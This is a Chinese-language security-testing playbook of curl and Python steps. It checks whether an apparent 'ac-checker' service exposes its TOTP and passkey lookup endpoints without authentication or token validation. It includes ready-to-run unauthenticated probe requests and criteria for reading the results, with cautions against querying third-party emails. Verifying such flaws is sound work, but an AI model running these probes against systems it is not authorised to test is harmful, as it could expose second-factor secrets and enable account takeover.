# ac-checker（明文 HTTP :8787）POST /api/v1/totp/lookup、POST /api/v1/passkey/lookup
# 零凭据可达 + 不校验 lookup token（open mode）：任意 key 都只回 not-found，不会回 unauthorized
#
# ── 前置条件 ────────────────────────────────────────────────────────────────
#   · 目标明文高位端口可直连（DNS 直指源站、无 Host 校验）；curl 必须 --noproxy '*'（否则响应被改写=假阴性）
#   · 零账号 / 零 Cookie / 零 Authorization / 零 X-API-Key
#   · 串行 ≥1.1s；只用自有域名邮箱或保留域取证，不要对第三方真实邮箱批量查
#   · 本检测只证明「门没锁 + 令牌校验缺失」，能不能查到数据取决于系统内是否真有该邮箱，属另一层事实
#
# ── 0) 取蓝图，确认两条 lookup 存在且匿名可用 ──────────────────────────────
H=http://<HOST>:8787
curl -sS --noproxy '*' "$H/api/v1/docs" -o docs.json -w '[%{http_code} %{size_download}B]\n'
python3 - <<'PY'
import json
d=json.load(open('docs.json'))
print('service=',d.get('service'),'auth.required=',d.get('auth',{}).get('required'))
for e in d.get('endpoints',[]):
    if 'lookup' in e.get('path',''): print(e['method'],e['path'],'|',e.get('desc'))
PY
# 判据（本例实测）：200；service=ac-checker；auth.required=false；端点表含
#   POST /api/v1/totp/lookup      （按邮箱查 TOTP 密钥/验证码）
#   POST /api/v1/passkey/lookup   （按邮箱查 passkey 注册信息）
#   另有 /api/v1/passkey/enable、/api/v1/passkey/login 为写/登录面，不要碰

# ── 1) 阴性基线：空体必须停在参数校验层，而不是 401/403 ─────────────────────
curl -sS --noproxy '*' -D - -X POST "$H/api/v1/passkey/lookup" -H 'Content-Type: application/json' --data '{}' | tail -3
# 判据：400 且 error 为「缺 email」一类参数错误（而非 unauthorized）
#   ⇒ 该端点没有前置鉴权中间件

# ── 2) 主判据：合法形状请求，零凭据直接进业务逻辑 ───────────────────────────
curl -sS --noproxy '*' -D - -X POST "$H/api/v1/passkey/lookup" \
  -H 'Content-Type: application/json' --data '{"email":"probe@example.com"}' | tail -3
curl -sS --noproxy '*' -D - -X POST "$H/api/v1/totp/lookup" \
  -H 'Content-Type: application/json' --data '{"email":"probe@example.com"}' | tail -3
# 命中形态（本例实测）：HTTP 201，body ~78B，{"ok":false,"reason":"not-found"} 一类
#   关键判据不是 201 本身，而是：**返回的是「查无此邮箱」业务结论，而不是 401/403**
#   ⇒ 请求已穿过鉴权层进入查询逻辑，且服务端把「查不到」与「无权限」区分开

# ── 3) 令牌校验缺失的判定（这是本漏洞的核心，不要只看 201）──────────────────
# 设计上应有 totp_lookup_token / passkey_lookup_token 之类的查询令牌：
#   a) 完全不传任何 key/token 字段 → 仍返回 not-found（不是 unauthorized）
#   b) 传一个错误 key（如 {"email":"...","key":"deadbeef"} / {"token":"wrong"}）→ **仍是 not-found**
#      而不是 unauthorized/invalid-key
#   ⇒ 说明该部署没有配置 lookup token（open mode），或代码虽有字段但未做校验
#   反向判据：若错 key 返回 401/403/invalid-token，则令牌校验存在，本结论不成立，改记为阴性
# 同时观察 /api/v1/docs 或 /api/v1/settings 是否回显 lookup_token 相关配置为空/未设置（旁证，非必须）

# ── 4) 数据命中面：必须诚实标注「可达 ≠ 可取」──────────────────────────────
# 用自有域名下的候选邮箱（如 admin@<自有域>、test@<自有域>、info@<自有域>）逐个查，串行 ≥1.1s，总量 ≤10
#   本例：6/6 全部 not-found ⇒ 未取得任何 TOTP secret / passkey 凭据，数据面未验证
#   只有出现 {"ok":true,...secret/passkey...} 才可升级为「未授权读取二次验证凭据」，属 critical 级
#   ⚠ 不要为了凑命中率去打真实第三方邮箱；这属于凭据抓取，不是漏洞验证

# ── 失败时的常见原因 ────────────────────────────────────────────────────────
#   · 404 且是 HTML/网关页 → 打到了 443 边缘或反代，回去确认明文源站端口
#   · 400 但 reason 不是缺 email（要 token/key 字段）→ 先读 /totp、/passkey 页面内联 JS 的字段名
#   · 所有请求都 401「未登录」→ 该部署开了全局鉴权，本形态不成立
#   · 201 但 reason 恒为 not-found 且换任何邮箱都一样 → 可能查询走的是本地空库/未接线，数据面不可用
#   · 走 mitm 代理后 body 长度漂移或变 server-error → 改 --noproxy '*' 重放
#   · 出现 429 → 降低频率；本端点通常无频控，出现 429 说明前面有网关
# ────────────────────────────────────────────────────────────────────────────